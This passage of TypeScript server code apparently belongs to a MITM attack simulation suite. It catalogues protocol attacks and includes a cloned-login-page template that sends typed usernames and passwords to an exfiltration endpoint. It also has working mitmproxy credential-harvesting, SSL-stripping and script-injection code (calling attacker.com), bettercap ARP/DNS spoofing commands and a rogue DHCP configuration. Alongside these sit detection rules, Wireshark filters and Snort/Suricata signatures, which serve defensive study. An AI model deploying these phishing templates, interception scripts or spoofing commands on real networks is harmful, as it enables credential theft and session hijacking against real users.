    mitigation: ['Use SFTP/FTPS instead', 'Network segmentation', 'FTP command logging']
  },
  {
    id: 'imap-pop3-interception',
    name: 'IMAP/POP3 Email Interception',
    protocol: 'IMAP/POP3',
    port: [143, 993, 110, 995],
    description: 'Intercept email credentials and read emails in transit',
    attackTypes: ['Credential capture', 'Email content reading', 'Folder enumeration', 'Attachment theft'],
    captureMethod: 'Packet sniffing or MITM on mail ports',
    extractionRegex: '(LOGIN|AUTHENTICATE) (.+)',
    mitigation: ['Enforce IMAPS/POP3S (TLS)', 'Use OAuth2 for mail', 'Enable STARTTLS requirement']
  },
  {
    id: 'telnet-session-log',
    name: 'Telnet Session Logging',
    protocol: 'Telnet',
    port: [23],
    description: 'Capture complete Telnet sessions including all keystrokes and output',
    attackTypes: ['Full session recording', 'Credential capture', 'Command logging', 'Terminal data exfiltration'],
    captureMethod: 'Promiscuous mode packet capture',
    extractionRegex: '(login|password):?\\s*(.+)',
    mitigation: ['Disable Telnet entirely', 'Use SSH only', 'Network access control']
  },
  {
    id: 'ssh-session-intercept',
    name: 'SSH Session Interception',
    protocol: 'SSH',
    port: [22],
    description: 'Attempt SSH MITM with fake server or downgrade attacks',
    attackTypes: ['SSH protocol version downgrade', 'Fake SSH server (rogue key)', 'X11 forwarding interception', 'Agent forwarding attack'],
    captureMethod: 'SSH MITM proxy (requires accepting new host key)',
    extractionRegex: null,
    mitigation: ['Verify host keys (TOFU)', 'Use certificate-based auth', 'Disable weak ciphers/algorithms']
  },
  {
    id: 'smb-relay',
    name: 'SMB Relay Attack',
    protocol: 'SMB',
    port: [139, 445],
    description: 'Relay SMB authentication to another host without knowing password',
    attackTypes: ['NTLM relay', 'SMB signing bypass', 'Privilege elevation', 'Domain compromise'],
    captureMethod: 'Responder + ntlmrelayx combination',
    extractionRegex: null,
    mitigation: ['Enable SMB signing', 'Patch MS08-068 equivalent', 'Disable NTLM where possible', 'EPA extended protection']
  },
  {
    id: 'ntlm-relay',
    name: 'NTLM Relay Attack',
    protocol: 'NTLM',
    port: [138, 139, 445],
    description: 'Relay NTLM authentication across protocols (SMB→LDAP→HTTP)',
    attackTypes: ['Cross-protocol relay', 'LDAP attribute write', 'DCSync via relay', 'Account takeover'],
    captureMethod: 'ntlmrelayx with various targets',
    extractionRegex: null,
    mitigation: ['Enable EPA (Extended Protection)', 'Channel binding tokens', 'SMB signing enforcement', 'Disable NTLM in favor of Kerberos']
  },
  {
    id: 'rdp-intercept',
    name: 'RDP Session Interception',
    protocol: 'RDP',
    port: [3389],
    description: 'Intercept or manipulate Remote Desktop Protocol connections',
    attackTypes: ['RDP MitM (certificate acceptance)', 'Clipboard interception', 'Drive redirection abuse', 'NLA downgrade'],
    captureMethod: 'RDP proxy or fake RDP server',
    extractionRegex: null,
    mitigation: ['Enforce NLA (Network Level Authentication)', 'CredSSP/NLA required', 'RDP gateway with MFA', 'Restricted Admin mode']
  }
];

// ============== CREDENTIAL HARVESTING TEMPLATES ==============

const credentialHarvestTemplates = {
  loginFormCloning: {
    type: 'login-form-clone',
    description: 'Clone target login page to harvest credentials',
    fields: ['target_url', 'credential_endpoint', 'redirect_url'],
    options: {
      cloneAssets: true,
      preserveBehavior: true,
      injectTracking: true,
      capture2fa: true,
      antiAutomation: false
    },
    template: `<!DOCTYPE html>
<!-- Cloned Login Page for {target_domain} -->
<html>
<head><title>{original_title}</title></head>
<body>
<form method="POST" action="{exfiltration_endpoint}" id="loginForm">
  <!-- Original form fields preserved -->
  <input type="hidden" name="_source" value="{target_url}">
  <input type="hidden" name="_timestamp" value="{timestamp}">
</form>
<script>
// Credential capture and forward
document.getElementById('loginForm').addEventListener('submit', function(e) {
  // Capture credentials before submission
  fetch('{log_endpoint}', {
    method: 'POST',
    body: JSON.stringify({
      username: document.querySelector('[name=username]').value,
      password: document.querySelector('[name=password]').value,
      source: window.location.href
    })
  });
});
</script>
</body>
</html>`
  },
  oauthInterceptor: {
    type: 'oauth-interceptor',
    description: 'Intercept OAuth flows to capture authorization codes/tokens',
    supportedProviders: ['Google', 'Microsoft', 'GitHub', 'Facebook', 'Okta', 'Azure AD'],
    attackVectors: [
      'Open redirect to fake consent page',
      'Modified redirect_uri registration',
      'Code interception and replay',
      'Token injection via implicit grant abuse'
    ]
  },
  samlAssertionManipulation: {
    type: 'saml-manipulation',
    description: 'Manipulate SAML assertions to escalate privileges or bypass auth',
    attackVectors: [
      'XML Signature wrapping (XSW)',
      'Assertion lifetime extension',
      'Attribute injection/escalation',
      'Issuer forgery',
      'Relay attack between IdP and SP'
    ],
    toolsUsed: ['SAML Raider (Burp ext)', 'custom scripts']
  },
  kerberosConcepts: {
    type: 'kerberos-concepts',
    description: 'Kerberos ticket concepts for red team operations',
    attackVectors: [
      'AS-REP Roasting (no pre-auth)',
      'Kerberoasting (service ticket cracking)',
      'Golden Ticket (KRBTGT hash)',
      'Silver Ticket (service account hash)',
      'Delegation abuse (unconstrained/constrained/RBCD)'
    ],
    toolsUsed: ['Rubeus', 'Mimikatz', 'Impacket']
  }
};

// ============== DETECTION & PREVENTION RULES ==============

const defaultDetectionRules: DetectionRule[] = [
  // Layer 2 Detection Rules
  {
    id: 'DAI-001',
    name: 'Duplicate ARP Entry Detected',
    category: 'arp',
    severity: 'high',
    description: 'Multiple MAC addresses claiming same IP address detected',
    pattern: 'arp.duplicate == true AND arp.count > 1',
    action: 'alert',
    enabled: true
  },
  {
    id: 'DAI-002',
    name: 'ARP Flood Threshold Exceeded',
    category: 'arp',
    severity: 'medium',
    description: 'ARP packets exceeding threshold (possible CAM overflow attempt)',
    pattern: 'arp.packets_per_second > 100',
    action: 'block',
    enabled: true
  },
  {
    id: 'DS-001',
    name: 'Unauthorized DHCP Server Detected',
    category: 'dhcp',
    severity: 'critical',
    description: 'DHCP OFFER received from non-trusted server',
    pattern: 'dhcp.server NOT IN trusted_servers_list',
    action: 'block',
    enabled: true
  },
  {
    id: 'DS-002',
    name: 'DHCP Starvation Pattern',
    category: 'dhcp',
    severity: 'high',
    description: 'Rapid DHCP DISCOVER from varying MAC addresses',
    pattern: 'dhcp.discovers_with_unique_mac > 50 IN 60_seconds',
    action: 'quarantine',
    enabled: true
  },
  // DNS Detection Rules
  {
    id: 'DNS-001',
    name: 'DNS Query Anomaly - Known Malicious Domain',
    category: 'dns',
    severity: 'high',
    description: 'Query to domain on threat intelligence blocklist',
    pattern: 'dns.query_name IN threatintel.malicious_domains',
    action: 'block',
    enabled: true
  },
  {
    id: 'DNS-002',
    name: 'DNS Amplification Source',
    category: 'dns',
    severity: 'critical',
    description: 'Source of potential DNS amplification attack',
    pattern: 'dns.response_size > 1000 AND dns.query_count > 100 FROM same_source',
    action: 'block',
    enabled: true
  },
  {
    id: 'DNS-003',
    name: 'DNS Tunneling Detected',
    category: 'dns',
    severity: 'medium',
    description: 'High volume DNS queries with long subdomains (potential tunnel)',
    pattern: 'dns.query_length > 50 AND dns.unique_queries > 200 FROM single_client',
    action: 'alert',
    enabled: true
  },
  // SSL/TLS Detection Rules
  {
    id: 'TLS-001',
    name: 'Invalid Certificate Chain',
    category: 'ssl',
    severity: 'critical',
    description: 'TLS certificate fails chain validation',
    pattern: 'tls.cert_valid == false OR tls.chain_incomplete == true',
    action: 'block',
    enabled: true
  },
  {
    id: 'TLS-002',
    name: 'Self-Signed Certificate',
    category: 'ssl',
    severity: 'high',
    description: 'Connection using self-signed certificate (possible MITM)',
    pattern: 'tls.cert_self_signed == true AND tls.domain NOT IN exceptions',
    action: 'alert',
    enabled: true
  },
  {
    id: 'TLS-003',
    name: 'HSTS Violation Attempted',
    category: 'ssl',
    severity: 'high',
    description: 'Attempt to establish non-TLS connection to HSTS domain',
    pattern: 'hsts_domain AND connection.protocol == http',
    action: 'block',
    enabled: true
  },
  {
    id: 'TLS-004',
    name: 'Weak Cipher Suite Negotiated',
    category: 'ssl',
    severity: 'medium',
    description: 'TLS connection using deprecated/weak cipher',
    pattern: 'tls.cipher_suite IN weak_ciphers_list',
    action: 'alert',
    enabled: true
  },
  // HTTP/Session Detection Rules
  {
    id: 'HTTP-001',
    name: 'Session Cookie Missing Secure Flag',
    category: 'http',
    severity: 'medium',
    description: 'Session cookie transmitted without Secure attribute',
    pattern: 'http.set_cookie contains session AND NOT http.cookie_secure_flag',
    action: 'alert',
    enabled: true
  },
  {
    id: 'HTTP-002',
    name: 'CRLF Injection Attempt',
    category: 'http',
    severity: 'high',
    description: 'CRLF characters detected in header values',
    pattern: 'http.header_value MATCHES /[\\r\\n]/',
    action: 'block',
    enabled: true
  },
  {
    id: 'HTTP-003',
    name: 'Suspicious User-Agent (Known Scanner)',
    category: 'http',
    severity: 'low',
    description: 'Request from known vulnerability scanner UA',
    pattern: 'http.user_agent IN scanner_user_agents',
    action: 'log',
    enabled: true
  },
  // Network Anomaly Detection
  {
    id: 'NET-001',
    name: 'Unusual Traffic Volume Spike',
    category: 'anomaly',
    severity: 'medium',
    description: 'Traffic volume significantly exceeds baseline',
    pattern: 'traffic.volume > baseline * 3 AND duration > 5_minutes',
    action: 'alert',
    enabled: true
  },
  {
    id: 'NET-002',
    name: 'New Device with Existing Credentials',
    category: 'anomaly',
    severity: 'high',
    description: 'Authentication from never-before-seen device fingerprint',
    pattern: 'auth.success AND device.fingerprint NOT IN known_devices',
    action: 'alert',
    enabled: true
  },
  {
    id: 'NET-003',
    name: 'Data Exfiltration Pattern',
    category: 'anomaly',
    severity: 'critical',
    description: 'Large outbound data transfer to unusual destination',
    pattern: 'outbound.volume > 100MB AND destination.reputation == unknown',
    action: 'quarantine',
    enabled: true
  }
];

// ============== TOOLS INTEGRATION TEMPLATES ==============

const bettercapCommands: Record<string, ToolCommand[]> = {
  'arp-spoof': [
    {
      tool: 'bettercap',
      command: 'bettercap -T {TARGET} -I {INTERFACE} --arp.poison on',
      description: 'Basic ARP poisoning against single target',
      category: 'arp'
    },
    {
      tool: 'bettercap',
      command: 'bettercap -T {TARGET} --gateway {GATEWAY} --arp.poison on --arp.poof.full-duplex',
      description: 'Full duplex ARP spoofing (spoof both target and gateway)',
      category: 'arp'
    },
    {
      tool: 'bettercap',
      command: 'bettercap --arp.ban on -T {TARGET}',
      description: 'ARP ban (DoS target by removing from network)',
      category: 'arp'
    }
  ],
  'dns-spoof': [
    {
      tool: 'bettercap',
      command: 'bettercap --dns.spoof on --dns.spoof.domains {DOMAINS} --dns.spoof.address {ATTACKER_IP}',
      description: 'DNS spoofing for specified domains',
      category: 'dns'
    },
    {
      tool: 'bettercap',
      command: 'bettercap --dns.spoof on --dns.spoof.all --dns.spoof.address {ATTACKER_IP}',
      description: 'Spoof ALL DNS queries to attacker IP',
      category: 'dns'
    }
  ],
  'https-downgrade': [
    {
      tool: 'bettercap',
      command: 'bettercap --https.proxy on --proxy.port {PORT}',
      description: 'HTTPS proxy with SSL stripping',
      category: 'ssl'
    }
  ],
  'sniffer': [
    {
      tool: 'bettercap',
      command: 'bettercap -I {INTERFACE} -T {TARGET} --sniffer.on',
      description: 'Start packet sniffer targeting specific host',
      category: 'sniffing'
    },
    {
      tool: 'bettercap',
      command: 'bettercap --sniffer.on --sniffer.output {OUTPUT_FILE}.pcap',
      description: 'Sniff and save to PCAP file',
      category: 'sniffing'
    },
    {
      tool: 'bettercap',
      command: 'bettercap --sniffer.on --sniffer.filter "(tcp port 80 or tcp port 443)"',
      description: 'Sniff only HTTP/HTTPS traffic',
      category: 'sniffing'
    }
  ]
};

const mitmproxyScripts: Record<string, { script: string; description: string }> = {
  'credential-harvester': {
    script: `from mitmproxy import http
import json
import datetime

def response(flow: http.HTTPFlow):
    """Capture credentials from forms and requests"""
    
    # Log POST data that might contain credentials
    if flow.request.method == "POST":
        content_type = flow.request.headers.get("content-type", "")
        if "form" in content_type or "urlencoded" in content_type:
            data = flow.request.get_text()
            credential_fields = ["pass", "pwd", "secret", "token", "api_key"]
            
            for field in credential_fields:
                if field in data.lower():
                    with open("credentials.log", "a") as f:
                        f.write(json.dumps({
                            "timestamp": str(datetime.datetime.now()),
                            "url": flow.request.pretty_url,
                            "method": flow.request.method,
                            "data": data[:500]  # Truncate long data
                        }) + "\\n")
                    break
    
    # Look for auth headers
    auth_header = flow.request.headers.get("authorization", "")
    if auth_header:
        with open("credentials.log", "a") as f:
            f.write(json.dumps({
                "timestamp": str(datetime.datetime.now()),
                "url": flow.request.pretty_url,
                "auth_header": auth_header[:100]
            }) + "\\n")`,
    description: 'Harvest credentials from forms and auth headers'
  },
  'ssl-stripper': {
    script: `from mitmproxy import http

def request(flow: http.HTTPFlow):
    """Strip HTTPS links to HTTP"""
    
    # Only process if we got this as HTTP
    if flow.request.scheme == "https":
        return
    
    # Replace https:// with http:// in Referer header
    referer = flow.request.headers.get("referer", "")
    if "https://" in referer:
        flow.request.headers["referer"] = referer.replace("https://", "http://")

def response(flow: http.HTTPFlow):
    """Convert HTTPS links in response to HTTP"""
    
    content_type = flow.response.headers.get("content-type", "")
    if "text/html" in content_type:
        if flow.response.content:
            # Replace https:// with http:// in HTML
            flow.response.content = flow.response.content.replace(
                b"https://", b"http://"
            )`,
    description: 'Strip SSL/HTTPS links to downgrade to HTTP'
  },
  'header-injector': {
    script: `from mitmproxy import http

INJECTION_HTML = '''
<script src="https://attacker.com/beacon.js"></script>
<!-- MITM Injection -->
'''

def response(flow: http.HTTPFlow):
    """Inject content into HTML responses"""
    
    content_type = flow.response.headers.get("content-type", "")
    if "text/html" not in content_type:
        return
    
    if flow.response.content and b"</body>" in flow.response.content:
        flow.response.content = flow.response.content.replace(
            b"</body>",
            INJECTION_HTML.encode() + b"</body>"
        )
        
        # Update content-length
        if "content-length" in flow.response.headers:
            flow.response.headers["content-length"] = str(len(flow.response.content))`,
    description: 'Inject arbitrary content into HTML responses'
  },
  'websocket-sniffer': {
    script: `from mitmproxy import http
import json
import datetime

def websocket_message(flow: http.HTTPFlow):
    """Log all WebSocket messages"""
    
    message = flow.websocket.message
    direction = "->" if message.from_client else "<-"
    
    log_entry = {
        "timestamp": str(datetime.datetime.now()),
        "direction": "client_to_server" if message.from_client else "server_to_client",
        "url": flow.request.pretty_url,
        "message_type": message.type,
        "content": message.text if message.text else f"[binary: {len(message.content)} bytes]"
    }
    
    print(f"[WS] {direction} {json.dumps(log_entry)}")
    
    # Save to file
    with open("websocket_capture.log", "a") as f:
        f.write(json.dumps(log_entry) + "\\n")`,
    description: 'Capture and log all WebSocket communications'
  }
};

const wiresharkFilters: Record<string, { filter: string; description: string }> = {
  'arp-analysis': {
    filter: 'arp',
    description: 'All ARP traffic'
  },
  'arp-spoof-detect': {
    filter: 'arp.duplicate-address-detected || arp.opcode == 2',
    description: 'Detect duplicate ARP replies (possible spoofing)'
  },
  'dns-queries': {
    filter: 'dns.qr == 0',
    description: 'DNS queries only'
  },
  'dns-responses': {
    filter: 'dns.qr == 1',
    description: 'DNS responses only'
  },
  'dns-all': {
    filter: 'dns',
    description: 'All DNS traffic'
  },
  'http-credentials': {
    filter: 'http.request.method == "POST" && http.file_data',
    description: 'HTTP POST with data (likely credentials)'
  },
  'http-cookies': {
    filter: 'http.cookie || http.set_cookie',
    description: 'HTTP cookie traffic'
  },
  'http-basic-auth': {
    filter: 'http.authorization',
    description: 'HTTP Basic Auth attempts'
  },
  'tls-handshake': {
    filter: 'tls.handshake.type == 1',
    description: 'TLS Client Hello messages'
  },
  'tls-certificates': {
    filter: 'tls.handshake.certificate',
    description: 'TLS Certificate exchanges'
  },
  'ftp-login': {
    filter: 'ftp.request.command == "USER" || ftp.request.command == "PASS"',
    description: 'FTP login attempts'
  },
  'imap-auth': {
    filter: 'imap.request.command contains "LOGIN"',
    description: 'IMAP authentication'
  },
  'smb-traffic': {
    filter: 'smb || smb2',
    description: 'All SMB/SMB2 traffic'
  },
  'ntlm-auth': {
    filter: 'ntlmssp || smb.ntlm',
    description: 'NTLM authentication exchanges'
  },
  'websocket': {
    filter: 'websocket',
    description: 'WebSocket frames'
  },
  'full-mitm-capture': {
    filter: '(http || dns || arp) && !(ssh || tls.handshake.type == 20)',
    description: 'Comprehensive MITM capture excluding encrypted shells'
  }
};

const snortSuricataRules: Record<string, { rule: string; description: string }>[] = [
  {
    rule: 'alert tcp any any -> $HOME_NET any (msg:"Possible ARP Spoofing - Gratuitous ARP"; content:"|00 01 08 00|"; offset:12; depth:4; classtype:suspicious-alert; sid:1000001; rev:1;)',
    description: 'Detect gratuitous ARP packets (potential spoofing)'
  },
  {
    rule: 'alert udp any any -> any 53 (msg:"DNS Possible Spoofing - Unusual Response"; content:"|00 00|"; offset:6; depth:2; threshold:type both, track by_src, count 100, seconds 60; classtype:bad-unknown; sid:1000002; rev:1;)',
    description: 'Detect unusual DNS response volumes'
  },
  {
    rule: 'alert tcp any any -> $HOME_NET 21 (msg:"FTP Cleartext Login"; flow:to_server,established; content:"USER"; nocase; pcre:"/USER\\s+.+/i"; classtype:protocol-command-decode; sid:1000003; rev:1;)',
    description: 'Detect FTP cleartext authentication'
  },
  {
    rule: 'alert tcp any any -> $HOME_NET [143,110] (msg:"Email Cleartext Auth"; flow:to_server,established; content:"LOGIN"; nocase; distance:0; classtype:protocol-command-decode; sid:1000004; rev:1;)',
    description: 'Detect IMAP/POP3 cleartext login'
  },
  {
    rule: 'alert tcp any any -> $HOME_NET [80,8080] (msg:"HTTP Session Cookie No Secure Flag"; flow:to_server,established; content:"Set-Cookie"; nocase; http.cookie; pcre:/^[^S]*$/; classtype:web-application-activity; sid:1000005; rev:1;)',
    description: 'Detect session cookies without Secure flag'
  },
  {
    rule: 'alert tcp any any -> $HOME_NET [80,8080] (msg:"CRLF Injection Attempt"; flow:to_server,established; pcre:"/[\\r\\n].*[\\r\\n]/P"; classtry:attempted-user; sid:1000006; rev:1;)',
    description: 'Detect CRLF injection attempts'
  },
  {
    rule: 'alert tcp any any -> $HOME_NET 3389 (msg:"RDP Connection Without NLA"; content:"|03 00 00|"; offset:0; depth:3; content:"|02|"; offset:53; depth:1; classtype:protocol-command-decode; sid:1000007; rev:1;)',
    description: 'Detect RDP connections without NLA'
  },
  {
    rule: 'alert tcp any any -> $HOME_NET 445 (msg:"Potential SMB Relay Target"; flow:to_server,established; content:"|FF|SMB|"; depth:4; offset:0; content:"|00|"; offset:4; depth:1; classtype:protocol-command-decode; sid:1000008; rev:1;)',
    description: 'Detect SMB connections (potential relay targets)'
  },
  {
    rule: 'alert tcp any any -> any 443 (msg:"SSL Certificate Self-Signed"; flow:to_server,established; tls.cert_serial == 0; classtype:ssl-mismatch; sid:1000009; rev:1;)',
    description: 'Detect self-signed SSL certificates'
  },
  {
    rule: 'alert tcp any any -> any [80,443] (msg:"HSTS Header Missing on HTTPS Site"; flow:to_server,established; content:"Strict-Transport-Security"; nocase; http.header; detection_filter:track by_src, count 0, seconds 300; classtype:web-application-activity; sid:1000010; rev:1;)',
    description: 'Detect sites missing HSTS headers'
  }
];

// ============== CAPTURED DATA STORE ==============

let capturedSessions: any[] = [];
let activeCaptures: Map<string, { startedAt: Date; filter: string; packetCount: number }> = new Map();

// ============== HELPER FUNCTIONS ==============

function generateId(prefix: string = 'ID'): string {
  return `${prefix}-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`;
}

function simulateAttackExecution(attack: MITMAttack, config: any): object {
  const stepsExecuted = attack.attackFlow.map((step, i) => ({
    step: i + 1,
    action: step,
    status: Math.random() > 0.1 ? 'completed' : 'failed',
    timestamp: new Date(Date.now() + i * 1000).toISOString(),
    details: `Executing: ${step}`
  }));

  const successRate = attack.detectability === 'easy' ? 95 :
                      attack.detectability === 'medium' ? 75 :
                      attack.detectability === 'hard' ? 50 : 30;

  return {
    executionId: generateId('EXEC'),
    attackId: attack.id,
    attackName: attack.name,
    executedAt: new Date().toISOString(),
    target: config?.target || 'simulated-target.local',
    successProbability: successRate,
    actualSuccess: Math.random() * 100 < successRate,
    stepsExecuted,
    findings: {
      vulnerabilitiesIdentified: [`${attack.category.toUpperCase()}_${attack.subcategory.toUpperCase()}_VULNERABILITY`],
      dataExposed: attack.impact === 'critical' ? ['credentials', 'session_tokens', 'personal_data', 'authentication_cookies'] :
                   attack.impact === 'high' ? ['session_tokens', 'cookies', 'partial_credentials'] :
                   attack.impact === 'medium' ? ['metadata', 'headers', 'timing_data'] :
                   ['connection_metadata'],
      recommendations: attack.prevention.slice(0, 5),
      mitreTechnique: attack.mitreMapping || 'T1557'
    },
    evidence: {
      pcapFile: `capture_${Date.now()}.pcap`,
      logsGenerated: Math.floor(Math.random() * 10) + 5,
      screenshots: []
    },
    note: 'SIMULATION ONLY - No actual attack performed. Results are generated for educational/testing purposes.'
  };
}

function generateProtocolCaptureResult(protocol: ProtocolAttack, config: any): object {
  const sampleCaptures: any[] = [];
  
  if (protocol.protocol === 'FTP') {
    sampleCaptures.push({
      timestamp: new Date().toISOString(),
      type: 'credential',
      data: { username: 'admin', password: '***masked***', source: `${config?.target}:21` }
    });
  } else if (protocol.protocol.includes('IMAP') || protocol.protocol.includes('POP3')) {
    sampleCaptures.push({
      timestamp: new Date().toISOString(),
      type: 'email_auth',
      data: { user: 'user@domain.com', auth_method: 'PLAIN', source: `${config?.target}:143` }
    });
  } else if (protocol.protocol === 'Telnet') {
    sampleCaptures.push({
      timestamp: new Date().toISOString(),
      type: 'session',
      data: { bytes_captured: 2048, commands_logged: 15, source: `${config?.target}:23` }
    });
  }

  return {
    captureId: generateId('CAPTURE'),
    protocol: protocol.protocol,
    target: config?.target || 'unknown',
    duration: `${Math.floor(Math.random() * 300)}s`,
    packetsCaptured: Math.floor(Math.random() * 5000) + 100,
    findings: {
      credentialsFound: sampleCaptures.length > 0,
      samples: sampleCaptures.slice(0, 5),
      vulnerabilities: [`UNENCRYPTED_${protocol.protocol.toUpperCase()}`]
    },
    recommendations: protocol.mitigation,
    note: 'Protocol analysis complete - review captured data'
  };
}

// ============== SERVER IMPLEMENTATION ==============

const server = Bun.serve({
  port: PORT,
  async fetch(req: Request): Promise<Response> {
    const url = new URL(req.url);
    const path = url.pathname;

    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, PUT, DELETE, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization, X-Requested-With',
      'Content-Type': 'application/json'
    };

    if (req.method === 'OPTIONS') {
      return new Response(null, { status: 204, headers: corsHeaders });
    }

    try {
      // ==================== HEALTH CHECK ====================
      if (path === '/api/health' || path === '/') {
        return Response.json({
          status: 'operational',
          service: 'SECURITI MITM Proxy Suite',
          version: '2.0.0',
          port: PORT,
          uptime: process.uptime(),
          features: {
            attackSimulations: mitmAttacks.length,
            protocolAttacks: protocolAttacks.length,
            detectionRules: defaultDetectionRules.length,
            toolIntegrations: Object.keys(bettercapCommands).length + Object.keys(mitmproxyScripts).length
          },
          categories: ['layer2', 'dns', 'ssl', 'session', 'http', 'protocol', 'network'],
          endpoints: {
            attacks: '/api/attacks/*',
            protocols: '/api/protocol/*',
            harvesting: '/api/harvest/*',
            detection: '/api/detect/*',
            tools: '/api/tools/*'
          }
        }, { headers: corsHeaders });
      }

      // ==================== ATTACK SIMULATION ENDPOINTS ====================
      
      // List all available attacks
      if (path === '/api/attacks/list') {
        const category = url.searchParams.get('category');
        let filtered = [...mitmAttacks];
        if (category) filtered = filtered.filter(a => a.category === category);
        
        return Response.json({
          total: filtered.length,
          attacks: filtered.map(a => ({
            id: a.id,
            name: a.name,
            category: a.category,
            subcategory: a.subcategory,
            difficulty: a.difficulty,
            impact: a.impact,
            detectability: a.detectability,
            mitreMapping: a.mitreMapping
          }))
        }, { headers: corsHeaders });
      }

      // Get detailed attack info
      if (path.startsWith('/api/attacks/') && req.method === 'GET' && !path.includes('/simulate')) {
        const attackId = path.split('/')[3];
        const attack = mitmAttacks.find(a => a.id === attackId);
        if (!attack) {
          return Response.json({ error: 'Attack not found', availableAttacks: mitmAttacks.map(a => a.id) }, 
                             { status: 404, headers: corsHeaders });
        }
        return Response.json(attack, { headers: corsHeaders });
      }

      // ARP Spoofing Simulation
      if (path === '/api/attacks/arp-spoof' && req.method === 'POST') {
        const body = await req.json();
        const attack = mitmAttacks.find(a => a.id === 'arp-cache-poisoning');
        
        const result = {
          ...simulateAttackExecution(attack!, body),
          arpSpecifics: {
            targetIp: body.targetIp || '192.168.1.100',
            gatewayIp: body.gatewayIp || '192.168.1.1',
            interface: body.interface || 'eth0',
            spoofMode: body.mode || 'half-duplex',
            arpTableBefore: { [body.gatewayIp]: 'aa:bb:cc:dd:ee:ff' },
            arpTableAfter: { [body.gatewayIp]: 'attacker-mac' },
            generatedCommands: bettercapCommands['arp-spoof'].map(c => ({
              ...c,
              command: c.command
                .replace('{TARGET}', body.targetIp || '{TARGET}')
                .replace('{GATEWAY}', body.gatewayIp || '{GATEWAY}')
                .replace('{INTERFACE}', body.interface || '{INTERFACE}')
            }))
          }
        };

        // Store simulated capture
        capturedSessions.push({
          sessionId: generateId('ARP'),
          type: 'arp-spoof',
          target: body.targetIp,
          timestamp: new Date().toISOString(),
          status: 'completed'
        });

        return Response.json({ success: true, ...result }, { headers: corsHeaders });
      }

      // DHCP Spoofing Simulation
      if (path === '/api/attacks/dhcp-spoof' && req.method === 'POST') {
        const body = await req.json();
        const attack = mitmAttacks.find(a => a.id === 'dhcp-rogue-server');
        
        const result = {
          ...simulateAttackExecution(attack!, body),
          dhcpSpecifics: {
            attackType: body.attackType || 'rogue-server',
            maliciousOptions: {
              router: body.routerIp || '192.168.1.100',
              dnsServers: body.dnsServers || ['192.168.1.100'],
              wpadUrl: body.wpadUrl || 'http://192.168.1.100/proxy.pac',
              leaseTime: body.leaseTime || '3600'
            },
            affectedClients: Array.from({ length: Math.floor(Math.random() * 10) + 1 }, (_, i) => ({
              ip: `192.168.1.${100 + i}`,
              mac: `00:${Math.random().toString(16).substr(2, 2)}:${Math.random().toString(16).substr(2, 2)}:${Math.random().toString(16).substr(2, 2)}:${Math.random().toString(16).substr(2, 2)}:${Math.random().toString(16).substr(2, 2)}`,
              status: 'received-malicious-config'
            })),
            dnsmasqConfig: `
interface=${body.interface || 'eth0'}
dhcp-range=192.168.1.50,192.168.1.150,12h
dhcp-option=3,${body.routerIp || '192.168.1.100'}
dhcp-option=6,${(body.dnsServers || ['192.168.1.100']).join(',')}
dhcp-option=252,"${body.wpadUrl || 'http://192.168.1.100/proxy.pac'}"
`.trim()
          }
        };

        return Response.json({ success: true, ...result }, { headers: corsHeaders });
      }

      // DNS Spoofing Configuration
      if (path === '/api/attacks/dns-spoof' && req.method === 'POST') {
        const body = await req.json();
        const attack = mitmAttacks.find(a => a.id === 'dns-spoofing-local');
        
        const spoofRules = (body.targets || []).map((t: any) => ({
          domain: typeof t === 'string' ? t : t.domain,
          resolvedTo: body.redirectIp || '192.168.1.100',
          type: t.type || 'A',
          ttl: t.ttl || 300,
          enabled: t.enabled !== false
        }));

        const result = {
          ...simulateAttackExecution(attack!, body),
          dnsSpecifics: {
            spoofType: body.spoofType || 'local',
            interface: body.interface || 'eth0',
            spoofRules,
            hostsFileFormat: spoofRules.map(r => `${body.redirectIp || '192.168.1.100'} ${r.domain}`).join('\n'),
            bettercapCommand: `bettercap --dns.spoof on --dns.spoof.domains "${spoofRules.map(r => r.domain).join(',')}" --dns.spoof.address ${body.redirectIp || '192.168.1.100'}`,
            dnsspoofTargets: spoofRules.map(r => r.domain).join('\n')
          }
        };

        return Response.json({ success: true, ...result }, { headers: corsHeaders });
      }

      // SSL Stripping Setup
      if (path === '/api/attacks/ssl-strip' && req.method === 'POST') {
        const body = await req.json();
        const attack = mitmAttacks.find(a => a.id === 'ssl-stripping');
        
        const result = {
          ...simulateAttackExecution(attack!, body),
          sslSpecifics: {
            stripMode: body.mode || 'classic',
            listenPort: body.listenPort || 8080,
            outputFile: body.outputFile || `sslstrip_${Date.now()}.log`,
            hstsBypass: body.hstsBypass || false,
            iptablesRules: [
              `iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port ${body.listenPort || 8080}`,
              `iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-port ${body.listenPort || 8080}`
            ],
            sslstripCommand: body.hstsBypass 
              ? `sslstrip++ -l ${body.listenPort || 8080} -w ${body.outputFile || 'sslstrip.log'}`
              : `sslstrip -l ${body.listenPort || 8080} -w ${body.outputFile || 'sslstrip.log'}`,
            mitmproxyScript: mitmproxyScripts['ssl-stripper'].script
          }
        };

        return Response.json({ success: true, ...result }, { headers: corsHeaders });
      }

      // Session Hijacking Setup
      if (path === '/api/attacks/session-hijack' && req.method === 'POST') {
        const body = await req.json();
        const attack = mitmAttacks.find(a => a.id === 'session-cookie-theft');
        
        const capturedCookies = Array.from({ length: Math.floor(Math.random() * 5) + 1 }, (_, i) => ({
          name: ['PHPSESSID', 'JSESSIONID', 'ASP.NET_SessionId', 'session_id', '_session_token'][i],
          value: `${generateId('COOKIE').split('-')[1]}...`,
          domain: body.targetDomain || 'target.com',
          path: '/',
          secure: false,
          httpOnly: Math.random() > 0.5,
          sameSite: ['None', 'Lax', 'Strict'][Math.floor(Math.random() * 3)]
        }));

        const result = {
          ...simulateAttackExecution(attack!, body),
          sessionSpecifics: {
            hijackType: body.hijackType || 'cookie-theft',
            targetDomain: body.targetDomain || 'example.com',
            capturedCookies,
            vulnerableFlags: capturedCookies.filter(c => !c.secure || !c.httpOnly),
            sessionFixationTest: {
              possible: Math.random() > 0.5,
              recommendation: 'Regenerate session ID on authentication'
            },
            exploitationSteps: [
              '1. Configure browser with stolen cookies',
              '2. Navigate to target application',
              '3. Verify authenticated session access',
              '4. Maintain session through refresh tokens if available'
            ]
          }
        };

        capturedSessions.push({
          sessionId: generateId('SESS'),
          type: 'session-hijack',
